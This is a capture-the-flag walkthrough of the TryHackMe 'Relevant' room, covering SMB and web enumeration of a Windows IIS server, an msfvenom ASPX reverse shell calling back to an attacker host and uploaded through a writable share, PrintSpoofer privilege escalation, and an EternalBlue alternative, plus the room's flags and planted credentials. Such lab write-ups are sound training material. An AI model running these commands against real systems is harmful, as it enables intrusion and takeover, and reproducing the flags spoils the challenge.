---
tags:
  - CTF
  - TryHackMe
  - writeup
  - aspx
  - eternalblue
  - iis
  - printspoofer
  - privesc
  - seimpersonateprivilege
  - smb
  - token-impersonation
  - webshell
  - windows
  - web-shell-upload
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{fdk4ka34vk346ksxfr21tg789ktf45}
  user: THM{fdk4ka34vk346ksxfr21tg789ktf45}
  root: THM{1fk5kf469devly1gl320zafgl345pv}
---

# Relevant — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Windows / SMB / Web Shell Upload / Token Impersonation
- **Link:** https://tryhackme.com/r/room/relevant
- **Creator:** TheMayor

---

## Summary

Black-box pentest scenario against a Windows Server 2016 box running IIS on two ports (80 and 49663), SMB on 445, and RDP on 3389. An anonymous-accessible SMB share (`nt4wrksv`) contains a `passwords.txt` with base64-encoded credentials for Bob and Bill. These credentials are a deliberate honeypot and not needed for exploitation. The key discovery is that the `nt4wrksv` SMB share maps to a web-accessible directory on port 49663, and the share is writable. Upload an ASPX reverse shell via SMB, trigger it via HTTP on port 49663, and land a shell as `IIS APPPOOL\DefaultAppPool`. Privesc abuses `SeImpersonatePrivilege` using PrintSpoofer to get SYSTEM.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{fdk4ka34vk346ksxfr21tg789ktf45}` |
| Root Flag | `THM{1fk5kf469devly1gl320zafgl345pv}` |

---

## Enumeration

### Port Scan

```
80/tcp    open  http          Microsoft IIS httpd 10.0
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows Server 2016 Standard 14393
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
49663/tcp open  http          Microsoft IIS httpd 10.0
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
```

Two IIS web servers (80 and 49663), SMB, RDP, and RPC.

### SMB Enumeration

```bash
smbclient -L //<TARGET_IP> -N
```

```
Sharename       Type      Comment
---------       ----      -------
ADMIN$          Disk      Remote Admin
C$              Disk      Default share
IPC$            IPC       Remote IPC
nt4wrksv        Disk
```

The `nt4wrksv` share is accessible without credentials and is **read/write**:

```bash
smbclient //<TARGET_IP>/nt4wrksv -N
smb: \> ls
  passwords.txt                       A       98  Sat Jul 25 17:15:33 2020
```

### Credential Discovery (Honeypot)

```bash
cat passwords.txt
# [User Passwords - Encoded]
# Qm9iIC0gIVBAJCRXMHJEITEyMw==
# QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk

echo "Qm9iIC0gIVBAJCRXMHJEITEyMw==" | base64 -d
# Bob - !P@$$W0rD!123

echo "QmlsbCAtIEp1dzRubmFNNG40MjA2OTY5NjkhJCQk" | base64 -d
# Bill - Juw4nnaM4n420696969!$$$
```

> [!warning] Honeypot Credentials
> These credentials are a deliberate trap. Bob's creds don't work for SMB authenticated access, RDP, or any other service. Bill's creds can technically be used with MS17-010 via Metasploit, but the room states Metasploit is not required and the intended path doesn't use these creds at all. Don't waste time here.

### Web Enumeration

Port 80 serves the default IIS welcome page. Directory brute-forcing on port 80 finds nothing useful.

Port 49663 also serves the default IIS page, but directory brute-forcing reveals a critical path:

```bash
gobuster dir -u http://<TARGET_IP>:49663 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50
```

Discovered: `/nt4wrksv/` -- the same name as the SMB share.

Confirming the SMB share and web directory are linked:

```bash
curl http://<TARGET_IP>:49663/nt4wrksv/passwords.txt
# [User Passwords - Encoded]
# Qm9iIC0gIVBAJCRXMHJEITEyMw==
# ...
```

The SMB share maps directly to the IIS web root subdirectory. Since the share is writable, anything uploaded via SMB is immediately served by IIS.

> [!important] SMB Share = Web Root
> Confirming this link is the pivotal moment of the box. Test by checking if files in the SMB share are accessible via `http://<IP>:49663/nt4wrksv/<filename>`. Once confirmed, any file you upload via SMB executes via IIS.

---

## Exploitation -- ASPX Web Shell via SMB

### Generate Reverse Shell

IIS on Windows executes `.aspx` files. Generate a reverse shell payload:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f aspx -o shell.aspx
```

> [!note] Meterpreter vs Plain Shell
> You can use `windows/x64/meterpreter_reverse_tcp` if running a Metasploit handler, or `windows/x64/shell_reverse_tcp` for a plain `nc` listener. The room says Metasploit isn't required, so a plain shell works fine.

### Upload via SMB

```bash
smbclient //<TARGET_IP>/nt4wrksv -N
smb: \> put shell.aspx
smb: \> ls
  passwords.txt                       A       98
  shell.aspx                          A    38409
```

### Trigger and Catch Shell

Start listener:
```bash
nc -lnvp 4444
```

Trigger the shell:
```bash
curl http://<TARGET_IP>:49663/nt4wrksv/shell.aspx
```

```
c:\windows\system32\inetsrv> whoami
iis apppool\defaultapppool
```

### User Flag

```
c:\> type c:\users\bob\desktop\user.txt
THM{fdk4ka34vk346ksxfr21tg789ktf45}
```

---

## Privilege Escalation -- SeImpersonatePrivilege + PrintSpoofer

### Privilege Check

```
c:\> whoami /priv

Privilege Name                Description                    State
============================= ============================== ========
SeAssignPrimaryTokenPrivilege Replace a process level token  Enabled
SeAuditPrivilege              Generate security audits       Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeCreateGlobalPrivilege       Create global objects          Enabled
SeImpersonatePrivilege        Impersonate a client after     Enabled
                              authentication
SeIncreaseQuotaPrivilege      Adjust memory quotas           Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

`SeImpersonatePrivilege` is enabled. This is standard for IIS application pool accounts and is the classic token impersonation privesc vector on Windows.

### PrintSpoofer

Standard potato exploits (JuicyPotato, RottenPotato) may not work on Windows Server 2016+. [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) is the modern alternative that abuses the Print Spooler service to impersonate SYSTEM.

**Upload PrintSpoofer via SMB:**

```bash
smbclient //<TARGET_IP>/nt4wrksv -N
smb: \> put PrintSpoofer.exe
```

**Execute from the shell:**

```
c:\inetpub\wwwroot\nt4wrksv> PrintSpoofer.exe -i -c cmd
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK

C:\Windows\system32> whoami
nt authority\system
```

### Root Flag

```
C:\> type c:\users\administrator\desktop\root.txt
THM{1fk5kf469devly1gl320zafgl345pv}
```

---

## Alternative Path -- MS17-010 (EternalBlue)

The box is also vulnerable to MS17-010 (EternalBlue). Using Bill's credentials from the honeypot file with Metasploit:

```
use exploit/windows/smb/ms17_010_psexec
set SMBUser Bill
set SMBPass Juw4nnaM4n420696969!$$$
set RHOSTS <TARGET_IP>
run
```

This gives a SYSTEM shell directly, bypassing the web shell and privesc chain entirely. The room's intended path is the manual route (SMB upload → ASPX shell → PrintSpoofer), but EternalBlue is documented as a valid alternative.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Bob's credentials for RDP/SMB auth | Honeypot, don't authenticate to anything useful |
| Bill's credentials for RDP | RDP login fails |
| Directory brute-force on port 80 | Nothing useful, default IIS page only |
| Uploading PHP shell instead of ASPX | IIS doesn't execute PHP by default |
| JuicyPotato for privesc | Doesn't work reliably on Windows Server 2016 with certain CLSID configurations |

---

## Bad Habits This Room Catches

> [!danger] **Directory Brute-Force EVERY HTTP Port — Not Just Port 80**
> Port 80 is a blank IIS default page. The critical `/nt4wrksv/` path is only on port 49663. Beginners run gobuster on port 80, find nothing, and assume the web surface is empty. Every HTTP port gets its own enumeration pass — high-numbered IIS ports frequently host different content than port 80.

> [!danger] **`whoami /priv` — Check Windows Token Privileges After Every Shell**
> The `IIS APPPOOL` account has `SeImpersonatePrivilege`, which is the standard privesc path on Windows service accounts. If you don't run `whoami /priv` after landing your shell, you won't know PrintSpoofer or JuicyPotato is an option. This is the Windows equivalent of checking `sudo -l` on Linux.

---

## Don't Walk Into This

> [!warning] **Spending Time on the Honeypot Credentials**
> Bob and Bill's base64-encoded passwords are deliberately planted to waste time. They don't work for RDP, authenticated SMB, or SSH. The instinct is "I found credentials, let me enumerate every service." But the writable SMB share + web directory correlation is the actual path. If decoded creds fail on two services, strongly consider they're a trap and move on.

> [!warning] **Uploading a PHP Shell to IIS Instead of ASPX**
> IIS doesn't execute PHP by default. The instinct from Linux experience is "webshell = PHP." On Windows IIS, the payload must be `.aspx` (or `.asp` for legacy). Always match your payload format to the web server technology: `.aspx` for IIS, `.php` for Apache/nginx, `.jsp` for Tomcat/JBoss.

---

## Key Lessons

> [!tip] Correlate SMB Shares with Web Directories
> When you find both SMB and IIS on a Windows box, always check if any SMB shares map to IIS web root directories. If a share is writable and web-accessible, you have an instant web shell upload vector.

> [!tip] Directory Brute-Force ALL Web Ports
> Port 80 had nothing. Port 49663 had the critical `/nt4wrksv/` directory. Always enumerate every HTTP port separately. High-numbered IIS ports often host different content than port 80.

> [!tip] Recognize Honeypot Credentials
> Credentials that are easy to find but don't lead anywhere are a deliberate time sink. If decoded creds fail on multiple services, move on and look for the actual attack path.

> [!tip] SeImpersonatePrivilege to SYSTEM
> Any Windows service account (IIS AppPool, MSSQL, etc.) with `SeImpersonatePrivilege` is one exploit away from SYSTEM. PrintSpoofer is the go-to for Server 2016/2019. JuicyPotato works on older systems. Know both.

> [!note] PrintSpoofer vs Potato Exploits
> JuicyPotato requires a valid CLSID and doesn't work on all Server 2016+ configurations. PrintSpoofer uses a different technique (abusing the Print Spooler service via named pipes) and is more reliable on modern Windows.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap`, `gobuster`/`dirsearch`
- `smbclient` (share enumeration + file upload)
- `msfvenom` (ASPX payload generation)
- `nc` (reverse shell listener)
- [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) (SeImpersonatePrivilege → SYSTEM)
- Metasploit `ms17_010_psexec` (alternative path)

---

## Tags

#ctf #thm #tryhackme #windows #smb #iis #aspx #webshell #seimpersonateprivilege #printspoofer #eternalblue #privesc #token-impersonation

---

*TryHackMe — Relevant | Pwned*
